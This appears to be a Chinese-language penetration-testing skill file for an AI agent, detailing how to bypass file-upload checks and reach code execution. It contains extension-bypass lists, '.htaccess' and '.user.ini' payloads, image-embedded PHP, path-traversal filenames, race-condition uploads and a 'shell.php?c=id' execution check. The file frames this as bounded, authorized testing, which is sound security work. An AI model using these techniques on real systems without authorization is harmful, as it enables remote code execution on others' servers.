---
name: file-upload-parser-chain
description: 打通"上传→落地→访问→解析执行"整条链，覆盖前端/Content-Type/扩展名/魔数/二次渲染五道校验与 Apache/Nginx/IIS 解析差异。有上传点、下载点或富文本附件功能，需要判断能否落地可执行文件或可控路径时加载。
license: MIT
---

# 上传与解析链

上传漏洞几乎从不是「上传成功」本身，而是「文件放在哪、谁能访问、由谁解析」。按校验维度逐层剥离，再用最小可逆步骤证明执行。

## 适用与前置

| 项 | 要求 |
|---|---|
| 目标类型 | 头像/附件/导入/富文本图片/工单附件/压缩包解压等任何接收文件的端点 |
| 权限 | 能完成上传的最低权限账号；有下载或预览能力更好（用于验证落地） |
| 工具 | `curl`、`ffuf`、`exiftool`、`convert`（ImageMagick）、`xxd`、`file`、`printf`；可选 `gobuster` |
| 平台工具 | `traffic_search(host=HOST)`、`traffic_get(id)` 取上传/访问报文 |
| 基线 | 先传一个正常文件，拿到成功响应、返回字段与可见路径，再开始变形 |

准备三件无害素材：`probe.jpg`（正常图）、`probe.jpg` 尾附标记的图片马、`mark.txt`（纯文本标记）。所有验证用唯一标记 `ARTEX_<随机串>`，便于在响应里定位。

## 六维校验清点

每维度一个探针，结论写进 `upload_matrix.json` 的 `checks` 字段。改一次、看一次响应，不要一次全改。

| 维度 | 探针 | 通过说明 | 被拒说明 |
|---|---|---|---|
| 前端 | 直接 `curl` 提交（绕开 `accept`/JS） | 服务端接受 | 服务端也校验，但前端检查可忽略 |
| Content-Type | 固定后缀，`type=` 依次 `image/png`→`application/octet-stream`→`text/php` | 某类型通过即说明按 MIME 判 | 全拒 → 判扩展名或魔数 |
| 扩展名 | 同内容依次 `.jpg`→`.jpg.php`→`.php5`→`.phtml` | 出现某后缀通过 → 黑名单可绕 | 全拒 → 白名单或双重校验 |
| 魔数 | 图片尾部附 `<?php ... ?>`，或纯文本前加 `GIF89a` | 接受即魔数/`getimagesize` 为主 | 拒 → 有内容解析或二次渲染 |
| 二次渲染 | 上传图片马，再下载服务端生成的缩略图，`grep -c MARK` | 标记仍在 → 可做图片马 | 标记消失 → 需压缩存活技巧 |
| 落地路径 | 读响应 `url`/`path`/`fileName`，或按命名规则枚举 | 可控或可预测 → 可访问 | 需目录枚举或带鉴权下载 |

上传模板（注意显式改 `filename` 与 `type`，这两处常被前端写死）：

```bash
curl -sS -i -X POST 'https://TARGET/upload' \
  -H "Cookie: sid=VALUE" \
  -F 'file=@probe.jpg;filename="shell.php";type=image/png' \
  -o RESULT_DIR/up/resp_01.http
```

## 后缀矩阵与解析差异

执行与否取决于「服务器怎么把后缀映射到处理器」，不是「后缀在不在黑名单」。先判栈再选后缀：

| 服务端形态 | 触发写法 | 判定要点 |
|---|---|---|
| Apache + `AddHandler ... .php` | `x.php.jpg`、`x.php.`、`x.php.jpg.php` | `mod_mime` 对文件名里每个扩展名依次套 handler，`.php` 不在末位也可能执行 |
| Apache + 误配 `AddHandler ... .jpg` | 任意 `x.jpg`（内容为 PHP） | 整个后缀族被映射到 PHP，此时后缀黑名单完全失效 |
| Apache + `.htaccess` | 先传 `AddType application/x-httpd-php .rce`，再传 `x.rce` | 仅对同目录及子目录生效 |
| Nginx + PHP-FPM | `/x.jpg/a.php`、`/x.jpg%00.php`、`/x.jpg/.php` | `cgi.fix_pathinfo=1` 时按 `PATH_INFO` 回退解析 |
| IIS < 7.0 | `x.asp;1.jpg` | 分号截断，后缀判定与实际解析不一致 |
| IIS（NTFS） | `x.asp::$DATA`、`x.asp:.jpg`、`x.asp::$data.` | 交替数据流，落盘名与解析名不同 |
| Tomcat / Jetty | `x.jsp/`、`x.jsp;.jpg`、`x.jsp%00.jpg` | 分号与路径参数被容器忽略 |
| Windows 落盘还原 | `x.php.`、`x.php `、`x.php<` | 尾点/尾空格/特殊字符被文件系统还原成 `.php` |

Nginx 的路径穿越变体一并试（上传目录与静态目录同源时最有效）：

```bash
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' 'https://TARGET/static/../uploads/PATH/shell.php'
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' 'https://TARGET/static/%2e%2e/uploads/PATH/shell.php'
```

细节与逐栈命令见 `${SKILL_DIR}/references/parser-quirks.md`。

## 变形阶梯

按成功率从高到低试，每级只改一个变量并留证据：

1. 双扩展名：`x.jpg.php`、`x.php.jpg`、`x.png.php5`
2. 大小写：`x.pHp`、`x.PhAr`、`x.PHTML`
3. 尾点与尾空格：`x.php.`、`x.php%20`、`x.php%0d%0a.jpg`（Windows 落盘还原）
4. 特殊分隔：`x.php::$DATA`、`x.asp;.jpg`、`x.jsp/`、`x.php/.jpg`
5. 少见后缀：`.pht` `.phtml` `.phar` `.phps` `.inc` `.asa` `.cer` `.asmx` `.jspx` `.jsw`
6. 配置文件：`.htaccess`（Apache）、`.user.ini`（PHP-FPM）、`web.config`（IIS）
7. 内容载体：图片马（尾附/元数据/压缩存活）、SVG、XML、ZIP（解压链）

`.user.ini` 内容（比 `.htaccess` 更常被忽视，PHP-FPM 下可自动前置脚本）：

```ini
auto_prepend_file=probe.jpg
```

`.htaccess` 模板（自包含，先 `AddType` 再让同目录文件命中处理器）：

```apache
AddType application/x-httpd-php .rce
# 部分环境需要放开自身可读
<Files ~ "^\.ht">
  Order allow,deny
  Allow from all
</Files>
```

配置类文件生效有延迟（`user_ini.cache_ttl` 常见 300 秒），判定前先重试访问，别把「还没生效」记成失败。

## 图片马与二次渲染

三种载体，按服务端是否重编码选择：

| 方式 | 构造 | 存活条件 |
|---|---|---|
| 尾附 | `printf '<?php echo "MARK"; ?>' >> probe.jpg` | 服务端不重编码、按原字节存储 |
| 元数据 | `exiftool -Comment='<?php echo "MARK"; ?>' probe.jpg` | EXIF 未被清洗，且解析器处理注释段 |
| 压缩存活 | GIF 全局色表 / PNG `PLTE` / JPEG 注释段内嵌 | 重编码保留调色板或注释 |

二次渲染验证：

```bash
curl -sS -o RESULT_DIR/up/thumb.jpg 'https://TARGET/thumb/PATH.jpg'
grep -c 'MARK' RESULT_DIR/up/thumb.jpg     # 0 = 重编码丢弃，需换载体
xxd RESULT_DIR/up/thumb.jpg | head -3
```

服务端把图当图片处理但保留原文件（原图 + 缩略图双存）时，攻击面在原图路径上，缩略图只是干扰。

## 落地路径与命名

路径可控性决定这条链是否闭环，比后缀更关键：

- 响应字段：`url`、`path`、`fileName`、`fileId`、`ossKey`、`downloadUrl`；逐个访问确认。
- 命名规则：时间戳、自增 ID、`md5(原名)`、UUID v1（可推时间）、保留原文件名（可带路径）。
- 路径穿越：`filename="../../webroot/x.jpg"`、`filename="..%2f..%2fstatic/x.jpg"`，仅当落盘路径由文件名拼接时生效。
- 目录枚举：`ffuf -u https://TARGET/uploads/FUZZ -w WORDLIST -mc 200`，先按日期/用户 ID 猜结构。
- 不可访问但仍需证明落地：用 `HEAD` 看 `Content-Length` 与上传字节数一致，或触发一次服务端解析报错（如把 `x.jpg` 当 PHP 解析时的语法错误）。

## 最小证明链

四步都要有报文，缺一步只能记 `attempted`：

```bash
# 1) 上传：拿 2xx + 返回路径
curl -sS -D RESULT_DIR/up/step1.hdr -X POST 'https://TARGET/upload' \
  -H "Cookie: sid=VALUE" -F 'file=@probe.jpg;filename="shell.php";type=image/png'

# 2) 落地：访问原始字节，确认未被改写
curl -sS -D RESULT_DIR/up/step2.hdr -o RESULT_DIR/up/landed.bin 'https://TARGET/uploads/PATH/shell.php'
file RESULT_DIR/up/landed.bin

# 3) 执行：响应里出现 marker 输出，而不是源码
curl -sS 'https://TARGET/uploads/PATH/shell.php?c=id' | head -5
#    出现 uid=...  → 执行成功
#    出现 <?php ... → 静态读取（源码泄露，不是 RCE）

# 4) 复核：换只读命令与不同 UA，确认不是偶发缓存
curl -sS -A 'ARTEX-PROBE/2' 'https://TARGET/uploads/PATH/shell.php?c=hostname'
```

判定口径：

| 现象 | 结论 |
|---|---|
| 返回 marker 输出 / 命令回显 | `proved`：解析执行 |
| 返回原始源码 | 未执行，但构成源码泄露（另开一行 `INFO-05` 记录） |
| 返回 200 且是二进制原图 | 落地成功但未执行，记 `attempted` + 已知路径 |
| 403 / 401 | 落地但无执行/读取权限，记 `attempted` |
| 404 | 路径不可预测，转目录枚举，仍失败记 `skipped(needs-path)` |
| 500 | 不构成执行证据；看错误详情再判 |

## 并发与竞争

当校验与落盘不是原子操作时，用并发抓窗口：

```bash
seq 1 20 | xargs -P 20 -I{} curl -sS -o RESULT_DIR/up/race_{}.out \
  -X POST 'https://TARGET/upload' -H "Cookie: sid=VALUE" \
  -F 'file=@probe.jpg;filename="shell.php";type=image/png'
curl -sS -o RESULT_DIR/up/race_check.bin 'https://TARGET/uploads/PATH/shell.php'
```

常见竞态：同名覆盖（后写覆盖已通过校验的旧文件）、被拒后残留（返回 400 但文件短暂存在）、扩展名重命名窗口（先 `.jpg` 通过校验，再并发覆盖为 `.php`）、临时目录共享。判定要给出命中次数与时间窗（如「20 次中 3 次访问到 marker」），并保证资源可回滚。

## 证据与产出

- 目录 `RESULT_DIR/up/`：`step1.hdr`、`step2.hdr`、`landed.bin`、`thumb.jpg`、`race_*.out`、`matrix.json`。
- `matrix.json` 每条：`{check, variation, filename, content_type, magic, http_code, landed_path, executed, marker_seen}`。
- 平台内绑流量：`traffic_search(host=HOST, url_contains="/upload")` → `traffic_get(id)`；上传与访问各一条，`role` 分别是 `proof` 与 `verification`。
- `report_finding`：`vulnclass` 用类目缩写（`file_upload` / `unrestricted_upload`，平台按自由文本存），`evidence` 写四步命令与关键输出；`severity` 按「执行」>「可控路径」>「类型绕过」递减。
- 台账行落 `BUSL-08`（非预期类型）与 `BUSL-09`（恶意文件）两条，状态分别记。

## 边界

只用带标记的无害文件，不上传真实 webshell、反弹或持久化载荷；执行验证限 `id`/`hostname`/`whoami` 这类只读命令，单端点执行请求 ≤5 次。`.htaccess`/`.user.ini`/`web.config` 验证后必须清理或覆盖回滚，并确认生效范围仅限上传目录。并发竞争不超过 20 并发、不反复刷同一资源。压缩包解压链只在隔离样本上验证，不投递炸弹（zip bomb）。任何一步会覆盖他人文件或改变业务数据，先停下换只读等价证明。

## 参考

- 绕过清单与后缀全集：`${SKILL_DIR}/references/upload-bypass-matrix.md`
- 解析差异与判定：`${SKILL_DIR}/references/parser-quirks.md`
- 本地知识库：`kb/upstream/patt/Upload Insecure Files/README.md`、`kb/upstream/patt/Upload Insecure Files/Configuration Apache .htaccess/README.md`
- 测试项：`kb/upstream/wstg/document/14-Business_Logic/08-Upload_of_Unexpected_File_Types.md`、`kb/upstream/wstg/document/14-Business_Logic/09-Upload_of_Malicious_Files.md`
- 防护侧对照（判断是否真漏洞）：`kb/upstream/cheatsheets/cheatsheets/File_Upload_Cheat_Sheet.md`
